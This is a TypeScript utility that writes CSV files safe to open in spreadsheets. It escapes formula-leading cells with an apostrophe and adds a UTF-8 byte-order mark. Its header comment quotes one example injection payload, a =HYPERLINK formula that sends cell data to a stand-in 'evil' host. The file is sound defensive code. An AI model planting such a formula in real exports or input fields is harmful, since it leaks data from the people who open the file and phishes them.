/**
 * CSV for spreadsheets people will open (P1-10).
 *
 * Excel, LibreOffice and Google Sheets execute a cell that starts with = + - @
 * (or a tab / carriage return before one) as a formula, so a student named
 * `=HYPERLINK("http://evil/?"&A1,"Click")` turns an export into a phishing
 * or data-exfiltration link on the admin's machine. Such cells get a leading
 * apostrophe, which spreadsheets show as text and hide.
 *
 * Output starts with a UTF-8 byte-order mark: without it Excel on Windows reads
 * the file as ANSI and Hindi / regional-language names become mojibake.
 */
const FORMULA_START = /^[=+\-@\t\r]/;

export function csvCell(value: unknown): string {
    let text = value === null || value === undefined ? '' : String(value);
    if (FORMULA_START.test(text)) text = `'${text}`;
    return `"${text.replace(/"/g, '""')}"`;
}

export function toCsv(rows: unknown[][]): string {
    return `\uFEFF${rows.map((row) => row.map(csvCell).join(',')).join('\r\n')}\r\n`;
}
